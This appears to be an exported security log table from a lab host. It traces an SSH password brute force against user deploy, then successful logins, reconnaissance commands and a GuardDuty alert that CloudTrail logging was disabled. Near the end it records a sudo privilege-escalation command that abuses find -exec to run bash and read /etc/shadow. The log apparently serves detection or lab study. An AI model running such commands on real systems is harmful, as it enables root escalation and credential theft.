| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dumpe2fs | dumpe2fs -h /dev/nvme0n1p16 | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut -d: -f 2- | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut | cut | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd |  | exec:cut ×2 | cut -d: -f 2- | seen 18x in 4h of baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cut | cut -d: -f 2- | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:date | date -d +%s | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | lab-app/deploy | exec:dpkg ×2 | /usr/bin/dpkg --print-foreign-architectures | never seen in baseline |
| 03:12:02 | lab-app | auth | lab-app/deploy | ssh:failed ×6 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | rare alert 5760 level 5 |
| 03:12:02 | lab-app | auditd |  | audit_user_login:sshd" ×3 |  | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×3 | check-new-relea | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /usr/bin/lsb_release -c -s | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:getopt | getopt --name lsb_release -o hvidrcas -l help,version,id,description,release,codename,all,short -- | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:tr | tr | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut -c1 | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:tr ×2 | tr [:upper:] [:lower:] | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×2 | check-new-relea | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /usr/bin/lsb_release -c -s | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:python3.12 | check-new-relea | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:getopt | getopt --name lsb_release -o hvidrcas -l help,version,id,description,release,codename,all,short -- | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c1 | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:tr | tr | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c2- | never seen in baseline |
| 03:12:03 | lab-app | auditd | lab-app/deploy | exec:tr ×2 | tr [:upper:] [:lower:] | never seen in baseline |
| 03:12:04 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | PAM 4 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (960 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (784 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45538/6 (3087 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39894/6 (960 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (784 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45538/6 (3087 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45534/6 (312 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (228 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45552/6 (3059 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:45540/6 (3059 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (228 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45552/6 (3059 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:12:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45540/6 (3059 bytes) | never seen in baseline |
| 03:12:09 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 03:12:13 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:12:13 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 03:12:14 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:12:14 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 03:12:14 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 03:12:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (240 bytes) | never seen in baseline |
| 03:12:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39932/6 (336 bytes) | never seen in baseline |
| 03:12:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (240 bytes) | never seen in baseline |
| 03:12:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39932/6 (336 bytes) | never seen in baseline |
| 03:12:30 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 36420 ssh2 | alert 40112 level 12 |
| 03:12:30 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 03:12:30 ip-10-20-10-16 sshd[4677]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 03:12:30 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 03:12:30 ip-10-20-10-16 (systemd)[4681]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 03:12:30 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:12:30 ip-10-20-10-16 sshd[4677]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:12:30 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:12:30 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3567B | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 03:12:30 | lab-app | auditd |  | exec:/bin/systemctl | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×4 | /bin/sh /usr/bin/egrep overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /usr/lib/update-notifier/update-motd-fsck-at-reboot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:id | id | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:uname | uname -a | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:cat | cat | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:head | head -2 | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:tail | tail | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:sudo ×2 | sudo | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | exec:ls | ls /home | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 03:12:39 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:12:40 | aws | guardduty | sso:alice | guardduty:Stealth:IAMUser/CloudTrailLoggingDisabled | severity 2 | GuardDuty finding |
| 03:12:40 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:12:40 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 03:12:41 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 03:12:41 ip-10-20-10-16 (sd-pam)[4682]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:12:41 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:12:41 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 03:12:41 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 03:12:51 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 03:12:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45538/6 (3087 bytes) | never seen in baseline |
| 03:12:51 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4823 bytes) | never seen in baseline |
| 03:12:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:36420/6 (5675 bytes) | never seen in baseline |
| 03:12:51 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 03:12:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:45538/6 (3087 bytes) | never seen in baseline |
| 03:12:51 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4823 bytes) | never seen in baseline |
| 03:12:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:36420/6 (5675 bytes) | never seen in baseline |
| 03:13:00 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:13:00 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3559B | never seen in baseline |
| 03:13:01 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 46016 ssh2 | alert 40112 level 12 |
| 03:13:01 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 03:13:01 ip-10-20-10-16 sshd[4754]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 03:13:01 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 03:13:01 ip-10-20-10-16 (systemd)[4758]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 03:13:01 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 03:13:01 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 03:13:01 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 03:13:01 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 03:13:01 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:env ×3 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:env | env | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:grep | grep -c ^processor /proc/cpuinfo | never seen in baseline |
| 03:13:01 | lab-app | auditd |  | exec:bc | bc | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f1 -d /proc/loadavg | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:bc | bc | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:date | /bin/date | never seen in baseline |
| 03:13:01 | lab-app | auditd | lab-app/deploy | exec:python3.12 | /usr/bin/python3 /usr/bin/landscape-sysinfo | never seen in baseline |
| 03:13:02 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 03:13:02 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | rare alert 5403 level 4 |
| 03:13:02 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 03:13:02 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 03:13:02 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | rare alert 5403 level 4 |
| 03:13:02 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:13:02 ip-10-20-10-16 sshd[4754]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:13:02 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 03:13:02 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:13:02 ip-10-20-10-16 sshd[4754]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×3 | landscape-sysin | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:who | who -q | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:chmod | chmod 0644 /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:find | find | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | egrep | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 03:13:02 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
